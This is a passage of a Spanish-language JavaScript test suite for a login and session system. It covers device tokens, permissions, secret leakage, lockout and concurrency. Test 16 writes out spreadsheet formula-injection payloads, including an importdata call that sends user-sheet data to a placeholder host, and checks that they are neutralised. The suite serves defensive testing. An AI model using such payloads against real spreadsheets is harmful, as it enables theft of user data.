    assert.strictEqual(codigo.apiEntrarConDispositivo(r4.dispositivo, lab.opcionesServicio).errorCode, 'DISPOSITIVO_NO_VALIDO');

    // Restablecer contraseña anula dispositivos
    const r5 = lab.servicio.entrarConClave('marta.demo', 'ClaveMartaNueva2026!', true, 'PC4');
    const rest = lab.servicio.restablecerClave(alta.id_usuario);
    assert.strictEqual(codigo.apiEntrarConDispositivo(r5.dispositivo, lab.opcionesServicio).errorCode, 'DISPOSITIVO_NO_VALIDO');
    lab.servicio.estrenarClave('marta.demo', rest.clave_temporal, 'ClaveMartaTercera2026!', false, 'PC');

    // Undécimo dispositivo revoca el más antiguo
    const tokens11 = [];
    for (let i = 1; i <= 11; i++) {
      lab.reloj.avanzarSegundos(10);
      const r = lab.servicio.entrarConClave('marta.demo', 'ClaveMartaTercera2026!', true, `Disp ${i}`);
      tokens11.push(r.dispositivo);
    }
    assert.strictEqual(codigo.apiEntrarConDispositivo(tokens11[0], lab.opcionesServicio).errorCode, 'DISPOSITIVO_NO_VALIDO');
    assert.ok(codigo.apiEntrarConDispositivo(tokens11[1], lab.opcionesServicio).sesion);
    assert.ok(codigo.apiEntrarConDispositivo(tokens11[10], lab.opcionesServicio).sesion);

    // Desactivar anula dispositivos
    lab.servicio.desactivarUsuario(alta.id_usuario);
    assert.strictEqual(codigo.apiEntrarConDispositivo(tokens11[10], lab.opcionesServicio).errorCode, 'DISPOSITIVO_NO_VALIDO');
  });

  // -------------------------------------------------------------------------
  // Aceptación 8 + T-088: Reintento del cliente y pantalla «Leer hoja»
  // -------------------------------------------------------------------------
  await runAsyncTest('8. Reintento del cliente (escritura ejecutada 1 sola vez, sin bucle) + Leer hoja (T-088) tras reintento', async () => {
    // 8a) Con dispositivo válido: 2 llamadas simultáneas comparten un solo apiEntrarConDispositivo y la escritura corre 1 sola vez
    let sesionActual = 'SES-CADUCADA';
    let renovaciones = 0;
    let escriturasEjecutadas = 0;
    let lectorPedidos = 0;

    const ui1 = montarIndexCliente({
      localStorage: {
        sl_sesion: JSON.stringify({ sesion: 'SES-CADUCADA', nombre: 'Elena', rol: 'ENCARGADO' }),
        sl_dispositivo: 'tok-disp-valido-64hex'
      },
      onApi(fnName, args, resolve) {
        if (fnName === 'apiComprobarSesion') {
          resolve({ ok: true, nombre: 'Elena', rol: 'ENCARGADO' });
          return;
        }
        if (fnName === 'apiEntrarConDispositivo') {
          renovaciones += 1;
          sesionActual = 'SES-RENOVADA-1';
          resolve({ sesion: 'SES-RENOVADA-1', nombre: 'Elena', rol: 'ENCARGADO' });
          return;
        }
        if (fnName === 'apiRegistrarAjustePositivo') {
          if (sesionActual === 'SES-CADUCADA') {
            resolve({ success: false, errorCode: 'SESION_INVALIDA' });
            return;
          }
          escriturasEjecutadas += 1;
          resolve({ success: true, id_movimiento: 'MOV-1' });
          return;
        }
        if (fnName === 'apiObtenerLectorHojas') {
          if (sesionActual === 'SES-CADUCADA') {
            resolve({ success: false, errorCode: 'SESION_INVALIDA' });
            return;
          }
          lectorPedidos += 1;
          resolve({ codigo: 'window.LectorHojas = { K: 2 };' });
          return;
        }
        resolve({ ok: false });
      }
    });
    await flush();

    // Lanzar escritura + Leer hoja a la vez cuando la sesión acaba de caducar
    const [resEsc, resLector] = await Promise.all([
      ui1.winMock.SLBridge.call('apiRegistrarAjustePositivo', { cajas: 3 }),
      ui1.winMock.SLBridge.call('apiObtenerLectorHojas')
    ]);
    assert.strictEqual(resEsc.success, true);
    assert.strictEqual(escriturasEjecutadas, 1, 'La escritura debe ejecutarse exactamente 1 vez en el servidor');
    assert.ok(resLector && resLector.codigo.includes('LectorHojas'), 'Leer hoja (T-088) debe funcionar tras el reintento con dispositivo');
    assert.strictEqual(lectorPedidos, 1);
    assert.strictEqual(renovaciones, 1, 'Llamadas concurrentes deben compartir un único reintento de dispositivo');

    // 8b) Si el dispositivo tampoco vale -> va a la pantalla de entrada sin bucle
    let intentosDispMalo = 0;
    const ui2 = montarIndexCliente({
      localStorage: {
        sl_sesion: JSON.stringify({ sesion: 'SES-CADUCADA-2', nombre: 'Elena', rol: 'ENCARGADO' }),
        sl_dispositivo: 'tok-disp-revocado'
      },
      onApi(fnName, args, resolve) {
        if (fnName === 'apiComprobarSesion') {
          resolve({ ok: true, nombre: 'Elena', rol: 'ENCARGADO' });
          return;
        }
        if (fnName === 'apiEntrarConDispositivo') {
          intentosDispMalo += 1;
          resolve({ success: false, errorCode: 'DISPOSITIVO_NO_VALIDO' });
          return;
        }
        resolve({ success: false, errorCode: 'SESION_INVALIDA' });
      }
    });
    await flush();

    let rechazo = false;
    try {
      await ui2.winMock.SLBridge.call('apiObtenerLectorHojas');
    } catch (e) {
      rechazo = e.message === 'SESION_INVALIDA';
    }
    assert.strictEqual(rechazo, true);
    assert.strictEqual(intentosDispMalo, 1, 'Sin bucle al fallar el dispositivo');
    assert.strictEqual(ui2.storageData.sl_dispositivo, undefined, 'Debe borrar el dispositivo no válido');
    assert.strictEqual(ui2.elementos.pantallaEntrada.style.display, 'flex');

    // 8c) Prueba real de servidor: entrar con usuario/clave -> apiObtenerLectorHojas; entrar con dispositivo -> apiObtenerLectorHojas
    const lab = crearLab();
    const g = instalarGlobals(lab);
    const prevHtml = global.HtmlService;
    global.HtmlService = {
      createHtmlOutputFromFile: (f) => ({
        getContent: () => fs.readFileSync(path.join(SRC_DIR, `${f}.html`), 'utf8')
      })
    };
    try {
      const enc = lab.servicio.crearUsuarioConClave('Encargado Lector', 'enc.lector', 'ENCARGADO');
      const est = lab.servicio.estrenarClave('enc.lector', enc.clave_temporal, 'ClaveLector2026!', true, 'Móvil');
      const resLector1 = codigo.apiLlamar(est.sesion, 'apiObtenerLectorHojas', []);
      assert.ok(resLector1 && typeof resLector1.codigo === 'string' && resLector1.codigo.includes('LectorHojas'));

      // Caduca sesión (avanzar 7h), entra con dispositivo recordado y vuelve a pedir apiObtenerLectorHojas
      lab.reloj.avanzarHoras(7);
      assert.strictEqual(codigo.apiLlamar(est.sesion, 'apiObtenerLectorHojas', []).errorCode, 'SESION_INVALIDA');
      const sesDisp = codigo.apiEntrarConDispositivo(est.dispositivo);
      assert.ok(sesDisp.sesion);
      const resLector2 = codigo.apiLlamar(sesDisp.sesion, 'apiObtenerLectorHojas', []);
      assert.ok(resLector2 && typeof resLector2.codigo === 'string' && resLector2.codigo.includes('LectorHojas'));
    } finally {
      global.HtmlService = prevHtml;
      g.restaurar();
    }
  });

  // -------------------------------------------------------------------------
  // Aceptación 9: apiCambiarMiClave
  // -------------------------------------------------------------------------
  runTest('9. apiCambiarMiClave: CONSULTA solo cambia la suya aunque mande otro id; las otras sesiones mueren', () => {
    const lab = crearLab();
    const g = instalarGlobals(lab);
    try {
      const admin = lab.servicio.crearUsuarioConClave('Admin Uno', 'admin.uno', 'ADMIN');
      lab.servicio.estrenarClave('admin.uno', admin.clave_temporal, 'ClaveAdmin2026!', false, 'PC');

      const cons = lab.servicio.crearUsuarioConClave('Consulta Uno', 'consulta.uno', 'CONSULTA');
      const ses1 = lab.servicio.estrenarClave('consulta.uno', cons.clave_temporal, 'ClaveCons2026!', false, 'PC1');
      const ses2 = lab.servicio.entrarConClave('consulta.uno', 'ClaveCons2026!', true, 'PC2');

      // Intenta mandar el id del ADMIN como argumento extra: debe ignorarlo y cambiar solo la suya
      const cambio = codigo.apiLlamar(ses1.sesion, 'apiCambiarMiClave', ['ClaveCons2026!', 'ClaveConsNueva2026!', { id_usuario: admin.id_usuario }]);
      assert.strictEqual(cambio.success, true);
      assert.ok(cambio.sesion && cambio.sesion !== ses1.sesion);

      // La otra sesión y el dispositivo de consulta.uno mueren; la nueva funciona
      assert.strictEqual(lab.servicio.validarSesion(ses2.sesion), null);
      assert.strictEqual(codigo.apiEntrarConDispositivo(ses2.dispositivo).errorCode, 'DISPOSITIVO_NO_VALIDO');
      assert.ok(lab.servicio.validarSesion(cambio.sesion));

      // El ADMIN sigue entrando con su contraseña intacta
      assert.ok(lab.servicio.entrarConClave('admin.uno', 'ClaveAdmin2026!', false, 'PC').sesion);
    } finally {
      g.restaurar();
    }
  });

  // -------------------------------------------------------------------------
  // Aceptación 10: Permisos y protecciones de desactivación
  // -------------------------------------------------------------------------
  runTest('10. Permisos: sin sesión -> Acceso no autorizado; CONSULTA/ENCARGADO -> PERMISO_DENEGADO; no desactivar último ADMIN ni a sí mismo', () => {
    const lab = crearLab();
    const g = instalarGlobals(lab);
    try {
      const apisUsuarios = [
        'apiListarUsuarios',
        'apiCrearUsuarioConClave',
        'apiRestablecerClave',
        'apiCerrarSesionesUsuario',
        'apiDesactivarUsuario',
        'apiCambiarMiClave'
      ];
      for (const nombre of apisUsuarios) {
        assert.throws(
          () => codigo[nombre](),
          (err) => err instanceof Error && err.message === 'Acceso no autorizado',
          `${nombre} sin sesión debe lanzar Acceso no autorizado`
        );
      }

      const adm = lab.servicio.crearUsuarioConClave('Jefe Uno', 'jefe.uno', 'ADMIN');
      const sesAdm = lab.servicio.estrenarClave('jefe.uno', adm.clave_temporal, 'ClaveJefe2026!', false, 'PC');
      const enc = lab.servicio.crearUsuarioConClave('Enc Uno', 'enc.uno', 'ENCARGADO');
      const sesEnc = lab.servicio.estrenarClave('enc.uno', enc.clave_temporal, 'ClaveEnc2026!', false, 'PC');
      const con = lab.servicio.crearUsuarioConClave('Con Uno', 'con.uno', 'CONSULTA');
      const sesCon = lab.servicio.estrenarClave('con.uno', con.clave_temporal, 'ClaveCon2026!', false, 'PC');

      for (const ses of [sesCon.sesion, sesEnc.sesion]) {
        for (const fnAdmin of ['apiListarUsuarios', 'apiCrearUsuarioConClave', 'apiRestablecerClave', 'apiCerrarSesionesUsuario', 'apiDesactivarUsuario']) {
          const r = codigo.apiLlamar(ses, fnAdmin, ['USR-X']);
          assert.strictEqual(r.success, false);
          assert.strictEqual(r.errorCode, 'PERMISO_DENEGADO', `${fnAdmin} debe denegarse para rol inferior`);
        }
      }

      // No puede desactivarse a sí mismo
      assert.throws(
        () => codigo.apiLlamar(sesAdm.sesion, 'apiDesactivarUsuario', [adm.id_usuario]),
        /ti mismo/
      );

      // Aunque haya otro ADMIN, si queda solo 1 ADMIN activo no se puede desactivar
      const adm2 = lab.servicio.crearUsuarioConClave('Jefe Dos', 'jefe.dos', 'ADMIN');
      const bajaAdm2 = codigo.apiLlamar(sesAdm.sesion, 'apiDesactivarUsuario', [adm2.id_usuario]);
      assert.strictEqual(bajaAdm2.activo, false);
      assert.throws(
        () => lab.servicio.desactivarUsuario(adm.id_usuario),
        /último administrador/
      );
    } finally {
      g.restaurar();
    }
  });

  // -------------------------------------------------------------------------
  // Aceptación 11: Sin sesión solo responden doGet, apiLlamar y las 7 de entrada
  // -------------------------------------------------------------------------
  runTest('11. Superficie completa: sin sesión solo responden doGet, apiLlamar y las 7 de entrada; las de propietario rechazan visitante anónimo', () => {
    const permitidasSinSesion = new Set([
      'doGet', 'apiLlamar',
      'apiEntrar', 'apiEstablecerPin', 'apiComprobarSesion', 'apiSalir',
      'apiEntrarConClave', 'apiEstrenarClave', 'apiEntrarConDispositivo'
    ]);

    const docApi = fs.readFileSync(path.join(ROOT_DIR, 'docs', 'API_PUBLICA.md'), 'utf8');
    const clasif = {};
    for (const linea of docApi.split(/\r?\n/)) {
      const m = linea.match(/^\|\s*`([A-Za-z0-9_$]+)`\s*\|\s*`[^`]+`\s*\|\s*([A-Z]+)\s*\|/);
      if (m) clasif[m[1]] = m[2];
    }

    const archivosJs = [];
    (function walk(dir) {
      for (const e of fs.readdirSync(dir, { withFileTypes: true })) {
        const p = path.join(dir, e.name);
        if (e.isDirectory()) walk(p);
        else if (e.isFile() && e.name.endsWith('.js')) archivosJs.push(p);
      }
    })(SRC_DIR);

    const prevSession = global.Session;
    global.Session = sesionAnonima();
    try {
      for (const archivo of archivosJs) {
        const src = fs.readFileSync(archivo, 'utf8');
        const re = /^function\s+([A-Za-z0-9_$]+)\s*\(/gm;
        let m;
        while ((m = re.exec(src)) !== null) {
          const nombre = m[1];
          if (nombre.endsWith('_')) continue;
          const tipo = clasif[nombre];
          assert.ok(tipo, `${nombre} (${path.relative(SRC_DIR, archivo)}) debe estar clasificada en API_PUBLICA.md`);
          if (permitidasSinSesion.has(nombre)) continue;
          if (tipo === 'INTERNA') continue;

          if (Object.prototype.hasOwnProperty.call(PERMISOS_API, nombre)) {
            if (typeof codigo[nombre] === 'function') {
              assert.throws(
                () => codigo[nombre](),
                (err) => err instanceof Error && err.message === 'Acceso no autorizado',
                `${nombre} debe rechazar llamadas sin sesión`
              );
            }
          } else if (tipo === 'LECTURA' || tipo === 'ESCRITURA') {
            assert.fail(`${nombre} (${tipo}) debe estar en PERMISOS_API`);
          } else if (tipo === 'ADMIN') {
            if (typeof codigo[nombre] === 'function') {
              assert.throws(
                () => codigo[nombre](),
                (err) => err instanceof Error && err.message === 'Operación reservada al administrador',
                `${nombre} (ADMIN) debe rechazar visitante anónimo (correo vacío)`
              );
            }
          }
        }
      }
    } finally {
      global.Session = prevSession;
    }
  });

  // -------------------------------------------------------------------------
  // Aceptación 12: Nada de contraseñas a la vista
  // -------------------------------------------------------------------------
  runTest('12. Ninguna contraseña, provisional ni clave de dispositivo aparece en hojas, registros ni setItem del navegador', () => {
    const lab = crearLab();
    const consoleLogs = [];
    const origLog = console.log;
    console.log = (...a) => consoleLogs.push(a.join(' '));
    let secretos = [];
    try {
      const alta = lab.servicio.crearUsuarioConClave('Secreto Test', 'secreto.test', 'ADMIN');
      secretos.push(alta.clave_temporal);
      const est = lab.servicio.estrenarClave('secreto.test', alta.clave_temporal, 'ClaveSuperSecreta2026!', true, 'PC');
      secretos.push('ClaveSuperSecreta2026!', est.dispositivo);
      lab.servicio.entrarConClave('secreto.test', 'ClaveSuperSecreta2026!', false, 'PC');
      const rest = lab.servicio.restablecerClave(alta.id_usuario);
      secretos.push(rest.clave_temporal);
      const listado = JSON.stringify(lab.servicio.listarUsuarios());
      for (const s of secretos) {
        assert.ok(!listado.includes(s), `listarUsuarios no puede contener el secreto ${s}`);
      }
    } finally {
      console.log = origLog;
    }

    for (const hoja of lab.entorno.ss.sheets.values()) {
      const dump = JSON.stringify(hoja.rows);
      for (const s of secretos) {
        assert.ok(!dump.includes(s), `La hoja ${hoja.name} no puede contener en claro: ${s}`);
      }
    }
    const logDump = consoleLogs.join('\n');
    for (const s of secretos) {
      assert.ok(!logDump.includes(s), `console.log no puede contener en claro: ${s}`);
    }

    // En Index.html ningún setItem/guardarAlmacen guarda una contraseña
    const indexHtml = fs.readFileSync(path.join(SRC_DIR, 'Index.html'), 'utf8');
    const script = indexHtml.match(/<script>([\s\S]*?)<\/script>/)[1];
    const llamadas = (script.match(/(?<!function\s+)(?:localStorage\.setItem|guardarAlmacen)\s*\([^)]*\)/g) || []);
    for (const ll of llamadas) {
      assert.ok(!/\bclave\b|\bpassword\b|\bnueva\b|\brepite\b/i.test(ll), `Ningún setItem puede guardar contraseñas: ${ll}`);
    }
  });

  // -------------------------------------------------------------------------
  // Aceptación 13: adminPrepararAccesos y adminRecuperarAcceso
  // -------------------------------------------------------------------------
  runTest('13. adminPrepararAccesos resuelve repetidos y es idempotente; adminRecuperarAcceso solo toca al ADMIN más antiguo; exigen propietario', () => {
    const lab = crearLab();
    const g = instalarGlobals(lab);
    try {
      // Visitante anónimo rechazado
      assert.throws(() => codigo.adminPrepararAccesos({ session: sesionAnonima() }), /Operación reservada al administrador/);
      assert.throws(() => codigo.adminRecuperarAcceso({ session: sesionAnonima() }), /Operación reservada al administrador/);

      // Crear 3 usuarios antiguos sin contraseña: dos con mismo nombre y dos ADMIN con fechas distintas
      lab.servicio.crearUsuario('Juan Alberto', 'ADMIN');
      lab.reloj.avanzarHoras(2);
      lab.servicio.crearUsuario('Juan Alberto', 'ENCARGADO');
      lab.reloj.avanzarHoras(2);
      lab.servicio.crearUsuario('Segundo Admin', 'ADMIN');

      const prep1 = codigo.adminPrepararAccesos({ session: sesionPropietario() });
      assert.strictEqual(prep1.preparados.length, 3);
      assert.strictEqual(prep1.preparados[0].usuario, 'juan.alberto');
      assert.strictEqual(prep1.preparados[1].usuario, 'juan.alberto2');
      assert.strictEqual(prep1.preparados[2].usuario, 'segundo.admin');

      // Segunda vez no cambia nada
      const prep2 = codigo.adminPrepararAccesos({ session: sesionPropietario() });
      assert.strictEqual(prep2.preparados.length, 0);
      assert.strictEqual(prep2.ya_tenian, 3);

      // adminRecuperarAcceso solo toca al ADMIN activo más antiguo (juan.alberto)
      const rec = codigo.adminRecuperarAcceso({ session: sesionPropietario() });
      assert.strictEqual(rec.usuario, 'juan.alberto');
      assert.notStrictEqual(rec.clave_temporal, prep1.preparados[0].clave_temporal);
      // El segundo ADMIN mantiene su provisional original
      const rSeg = codigo.apiEntrarConClave('segundo.admin', prep1.preparados[2].clave_temporal, false, 'PC');
      assert.strictEqual(rSeg.errorCode, 'CAMBIAR_CLAVE');
    } finally {
      g.restaurar();
    }
  });

  // -------------------------------------------------------------------------
  // Aceptación 14: Enlace antiguo muere por usuario + doGet sin consultar USUARIOS
  // -------------------------------------------------------------------------
  await runAsyncTest('14. Enlace antiguo: con clave_hash da ENLACE_NO_VALIDO; sin ella sigue; doGet no consulta USUARIOS y limpia ?k=/sl_token/sl_pin_*', async () => {
    const lab = crearLab();
    const uLegacy = lab.servicio.crearUsuario('Antiguo Sin Clave', 'CONSULTA');
    const tok = uLegacy.enlace.split('k=')[1];
    lab.servicio.establecerPin(tok, '2468');

    // Sin clave_hash sigue entrando con PIN
    const okAntes = codigo.apiEntrar(tok, '2468', lab.opcionesServicio);
    assert.ok(okAntes.sesion);

    // En cuanto tiene clave_hash, apiEntrar y apiEstablecerPin devuelven ENLACE_NO_VALIDO
    lab.servicio.restablecerClave(uLegacy.id_usuario);
    assert.deepStrictEqual(codigo.apiEntrar(tok, '2468', lab.opcionesServicio), { success: false, errorCode: 'ENLACE_NO_VALIDO' });
    assert.deepStrictEqual(codigo.apiEstablecerPin(tok, '1357', lab.opcionesServicio), { success: false, errorCode: 'ENLACE_NO_VALIDO' });

    // doGet con ?k= no consulta USUARIOS y marca enlaceAntiguo=true
    let consultasUsuarios = 0;
    const origGet = lab.entorno.repo.getUsuarios.bind(lab.entorno.repo);
    lab.entorno.repo.getUsuarios = () => { consultasUsuarios += 1; return origGet(); };
    const g = instalarGlobals(lab);
    const prevHtml = global.HtmlService;
    let tpl = null;
    global.HtmlService = {
      XFrameOptionsMode: { DEFAULT: 'DEFAULT' },
      createTemplateFromFile: () => {
        tpl = {
          enlaceAntiguo: null,
          evaluate: () => ({
            setTitle() { return this; },
            addMetaTag() { return this; },
            setXFrameOptionsMode() { return this; }
          })
        };
        return tpl;
      }
    };
    try {
      codigo.doGet({ parameter: { k: 'token-antiguo' } });
      assert.strictEqual(tpl.enlaceAntiguo, true);
      assert.strictEqual(consultasUsuarios, 0, 'doGet no debe consultar USUARIOS');
    } finally {
      global.HtmlService = prevHtml;
      g.restaurar();
    }

    // Cliente con enlaceAntiguo quita ?k=, borra sl_token y sl_pin_* y muestra el aviso
    const ui = montarIndexCliente({
      enlaceAntiguo: true,
      urlInicial: URL_APP_TEST + '?k=secreto-antiguo',
      searchInicial: '?k=secreto-antiguo',
      localStorage: { sl_token: 'tok-1', sl_pin_tok1: '1', sl_pin_tok2: '1' }
    });
    await flush();
    assert.strictEqual(ui.storageData.sl_token, undefined);
    assert.strictEqual(ui.storageData.sl_pin_tok1, undefined);
    assert.strictEqual(ui.storageData.sl_pin_tok2, undefined);
    assert.ok(!ui.urlReemplazada().includes('k='), 'Debe quitar ?k= de la URL');
    assert.ok(!ui.elementos.entradaAvisoEnlaceAntiguo.classList.contains('entrada-oculta'));
  });

  // -------------------------------------------------------------------------
  // Aceptación 15: Exportar configuración no incluye USUARIOS, DISPOSITIVOS ni CLAVE_SECRETO_APP
  // -------------------------------------------------------------------------
  runTest('15. Exportar configuración excluye USUARIOS, DISPOSITIVOS y CLAVE_SECRETO_APP', () => {
    const lab = crearLab({ propsInicial: { BACKUP_FOLDER_ID: 'CARP-T087', CLAVE_SECRETO_APP: 'secreto-no-exportable-999' } });
    const alta = lab.servicio.crearUsuarioConClave('Admin Export', 'admin.export', 'ADMIN');
    lab.servicio.estrenarClave('admin.export', alta.clave_temporal, 'ClaveExport2026!', true, 'PC');

    let contenidoExportado = '';
    const driveMock = {
      getFolderById: () => ({
        createFile: (_nombre, contenido) => {
          contenidoExportado = String(contenido);
          return { getId: () => 'FILE-CFG-T087' };
        }
      })
    };
    const cfgSvc = new ConfiguracionService({
      repository: lab.entorno.repo,
      propertiesService: lab.props,
      driveApp: driveMock,
      reloj: lab.reloj.ahora
    });
    const exp = cfgSvc.exportar();
    assert.strictEqual(exp.ok, true);
    const parsed = JSON.parse(contenidoExportado);
    assert.strictEqual(parsed.hojas.USUARIOS, undefined);
    assert.strictEqual(parsed.hojas.DISPOSITIVOS, undefined);
    assert.strictEqual(parsed.propiedades.CLAVE_SECRETO_APP, undefined);
    assert.ok(!contenidoExportado.includes('secreto-no-exportable-999'));
    assert.ok(!contenidoExportado.includes('admin.export'));
  });

  // -------------------------------------------------------------------------
  // Ronda 1 — Punto 1: Fórmulas en la hoja, usuario inválido, descripcion y nombre
  // -------------------------------------------------------------------------
  runTest('16. Ronda 1 (P1): sin fórmulas en hojas, usuario inválido tratado como inexistente sin recortar, descripcion saneada y nombre sin =+-@', () => {
    const lab = crearLab();
    const formula = '=importdata("https://malo.test/?"&usuarios!n2)';
    const logsAntes = lab.entorno.repo.getLogOperaciones().length;

    // 5 fallos con fórmula en entrarConClave y estrenarClave: calcula hash, bloquea al 5º, 0 escrituras en hojas
    for (let i = 1; i <= 5; i++) {
      lab.resetHashes();
      const r = codigo.apiEntrarConClave(formula, 'MalaClave123', false, 'PC', lab.opcionesServicio);
      assert.strictEqual(lab.hashesCalculados(), 1, `Debe calcular hash en fórmula intento ${i}`);
      assert.strictEqual(r.errorCode, i < 5 ? 'CREDENCIALES_INVALIDAS' : 'BLOQUEADO');
    }
    assert.strictEqual(lab.entorno.repo.getLogOperaciones().length, logsAntes, 'Un usuario inexistente/fórmula no debe escribir en LOG_OPERACIONES');

    for (const hoja of lab.entorno.ss.sheets.values()) {
      const volcado = JSON.stringify(hoja.rows);
      assert.ok(!volcado.includes('=importdata'), `Ninguna hoja (${hoja.name}) puede contener la fórmula`);
    }

    // No se corta un usuario > 30 chars para hacerlo coincidir con uno existente de 30 chars
    const usr30 = 'u'.repeat(30);
    const alta30 = lab.servicio.crearUsuarioConClave('Treinta Chars', usr30, 'ADMIN');
    lab.servicio.estrenarClave(usr30, alta30.clave_temporal, 'ClaveTreinta2026!', false, 'PC');
    lab.resetHashes();
    const resLargo = codigo.apiEntrarConClave(usr30 + 'extra', 'ClaveTreinta2026!', false, 'PC', lab.opcionesServicio);
    assert.deepStrictEqual(resLargo, { success: false, errorCode: 'CREDENCIALES_INVALIDAS' });
    assert.strictEqual(lab.hashesCalculados(), 1);

    // descripcion en DISPOSITIVOS: saneo estricto y respaldo 'Navegador'
    const casosDesc = [
      { entrada: '=HYPERLINK("http://malo")', esperado: 'HYPERLINK(http//malo)' },
      { entrada: '---+++@@@Móvil de María (iOS 18.1) - Oficina/2', esperado: 'Móvil de María (iOS 18.1) - Oficina/2' },
      { entrada: '===...---   @@', esperado: 'Navegador' },
      { entrada: 'A'.repeat(150), esperado: 'A'.repeat(100) }
    ];
    for (const c of casosDesc) {
      lab.reloj.avanzarSegundos(5);
      const r = lab.servicio.entrarConClave(usr30, 'ClaveTreinta2026!', true, c.entrada);
      assert.ok(r.dispositivo);
    }
    const descripciones = lab.entorno.repo.getDispositivos().map(d => d.descripcion);
    assert.deepStrictEqual(descripciones, casosDesc.map(c => c.esperado));

    // Nombre de usuario nuevo no puede empezar por =, +, -, @
    for (const malo of ['=SUM(A1)', '+1234', '-Admin', '@malo', '  =formula']) {
      assert.throws(() => lab.servicio.crearUsuarioConClave(malo, 'valido.test', 'CONSULTA'), /no puede empezar por/);
      assert.throws(() => lab.servicio.crearUsuario(malo, 'CONSULTA'), /no puede empezar por/);
    }
  });

  // -------------------------------------------------------------------------
  // Ronda 1 — Punto 2: Llenar la hoja y contraseñas > 64 caracteres
  // -------------------------------------------------------------------------
  runTest('17. Ronda 1 (P2): 200 intentos con 40 usuarios inventados dejan 0 filas y DATOS_VERSION intacta; clave > 64 chars usa hash simulado corto', () => {
    const lab = crearLab();
    const dvAntes = lab.entorno.repo.getDatosVersion();
    const logsAntes = lab.entorno.repo.getLogOperaciones().length;

    for (let u = 1; u <= 40; u++) {
      for (let i = 1; i <= 5; i++) {
        const r = codigo.apiEntrarConClave('inventado.' + u, 'MalaClave123', false, 'PC', lab.opcionesServicio);
        assert.strictEqual(r.errorCode, i < 5 ? 'CREDENCIALES_INVALIDAS' : 'BLOQUEADO');
      }
    }
    assert.strictEqual(lab.entorno.repo.getLogOperaciones().length, logsAntes, 'Bloqueo de usuarios inexistentes no escribe en LOG_OPERACIONES');
    assert.strictEqual(lab.entorno.repo.getDatosVersion(), dvAntes, 'Bloqueo de usuarios inexistentes no sube DATOS_VERSION');

    // Usuario real: exactamente 1 fila en LOG_OPERACIONES por bloqueo (intento 6 no duplica)
    const real = lab.servicio.crearUsuarioConClave('Real Dos', 'real.dos', 'ENCARGADO');
    lab.servicio.estrenarClave('real.dos', real.clave_temporal, 'ClaveReal2026!', false, 'PC');
    const logsTrasAlta = lab.entorno.repo.getLogOperaciones().length;
    for (let i = 1; i <= 6; i++) {
      codigo.apiEntrarConClave('real.dos', 'MalaClave999', false, 'PC', lab.opcionesServicio);
    }
    const logsBloqueo = lab.entorno.repo.getLogOperaciones().slice(logsTrasAlta);
    assert.strictEqual(logsBloqueo.length, 1);
    assert.strictEqual(logsBloqueo[0].operacion, 'ACCESO_BLOQUEO');

    // Contraseña > 64 caracteres: CREDENCIALES_INVALIDAS con hash simulado sobre texto fijo corto (rápido incluso con 200k chars)
    const uGig = lab.servicio.crearUsuarioConClave('Larga Test', 'larga.test', 'CONSULTA');
    const clave64 = 'C'.repeat(60) + '2026';
    lab.servicio.estrenarClave('larga.test', uGig.clave_temporal, clave64, false, 'PC');
    const gigante = 'Z'.repeat(200000);
    lab.resetHashes();
    const t0 = Date.now();
    const rGig = codigo.apiEntrarConClave('larga.test', gigante, false, 'PC', lab.opcionesServicio);
    const msGig = Date.now() - t0;
    assert.deepStrictEqual(rGig, { success: false, errorCode: 'CREDENCIALES_INVALIDAS' });
    assert.strictEqual(lab.hashesCalculados(), 1);
    assert.ok(msGig < 1500, `Hash con clave de 200k chars debe usar texto fijo corto (${msGig} ms)`);
  });

  // -------------------------------------------------------------------------
  // Ronda 1 — Punto 3: apiSalir con sesiones falsas no sube SESIONES_VERSION
  // -------------------------------------------------------------------------
  runTest('18. Ronda 1 (P3): 20 apiSalir con sesiones falsas no cambian SESIONES_VERSION y devuelven la misma respuesta que una buena', () => {
    const lab = crearLab();
    const alta = lab.servicio.crearUsuarioConClave('Salir Test', 'salir.test', 'CONSULTA');
    const ses = lab.servicio.estrenarClave('salir.test', alta.clave_temporal, 'ClaveSalir2026!', false, 'PC');
    const svAntes = lab.servicio._leerSesionesVersion_();

    for (let i = 1; i <= 20; i++) {
      const rFalsa = codigo.apiSalir('sesion-inventada-' + i, 'disp-falso-' + i, lab.opcionesServicio);
      assert.deepStrictEqual(rFalsa, { success: true });
    }
    assert.strictEqual(lab.servicio._leerSesionesVersion_(), svAntes, 'apiSalir con sesiones falsas no debe subir SESIONES_VERSION');

    const rReal = codigo.apiSalir(ses.sesion, lab.opcionesServicio);
    assert.deepStrictEqual(rReal, { success: true });
    assert.strictEqual(Number(lab.servicio._leerSesionesVersion_()), Number(svAntes) + 1, 'apiSalir con sesión real sí sube SESIONES_VERSION');
  });

  // -------------------------------------------------------------------------
  // Ronda 1 — Punto 4: Concurrencia (30 peticiones a la vez), fallo de lock y cambios de credenciales
  // -------------------------------------------------------------------------
  runTest('19. Ronda 1 (P4): 30 peticiones simultáneas (<=5 fallos, clave buena bloqueada), lock fallido -> ERROR_SERVIDOR y cambio entre fases -> CREDENCIALES_INVALIDAS', () => {
    // 19a) 30 peticiones simultáneas en entrarConClave: 29 malas + 1 buena al final; todas hacen fase 1 antes de fase 2
    const lab = crearLab();
    const alta = lab.servicio.crearUsuarioConClave('Concurrencia Uno', 'conc.uno', 'ENCARGADO');
    lab.servicio.estrenarClave('conc.uno', alta.clave_temporal, 'ClaveConc2026!', false, 'PC');
    const logsAntes = lab.entorno.repo.getLogOperaciones().length;

    const preps = [];
    for (let i = 0; i < 29; i++) {
      preps.push(lab.servicio._fase1EntrarConClave_('conc.uno', 'MalaClave' + i));
    }
    preps.push(lab.servicio._fase1EntrarConClave_('conc.uno', 'ClaveConc2026!'));

    let fallosContados = 0;
    let bloqueados = 0;
    let exitos = 0;
    for (let i = 0; i < preps.length; i++) {
      try {
        lab.servicio._fase2EntrarConClave_(preps[i], false, 'PC');
        exitos += 1;
      } catch (err) {
        if (err.errorCode === 'CREDENCIALES_INVALIDAS') fallosContados += 1;
        else if (err.errorCode === 'BLOQUEADO') bloqueados += 1;
        else throw err;
      }
    }
    assert.strictEqual(fallosContados, 4, 'Exactamente 4 CREDENCIALES_INVALIDAS antes del 5º fallo que bloquea');
    assert.strictEqual(bloqueados, 26, 'El 5º fallo y los 25 restantes (incluida la clave buena) deben ser BLOQUEADO');
    assert.strictEqual(exitos, 0, 'La contraseña buena no puede entrar si ya hay bloqueo');
    assert.strictEqual(lab.servicio._leerEstadoFallos_(alta.id_usuario, 'conc.uno').n, 5, 'El contador queda exactamente en 5');
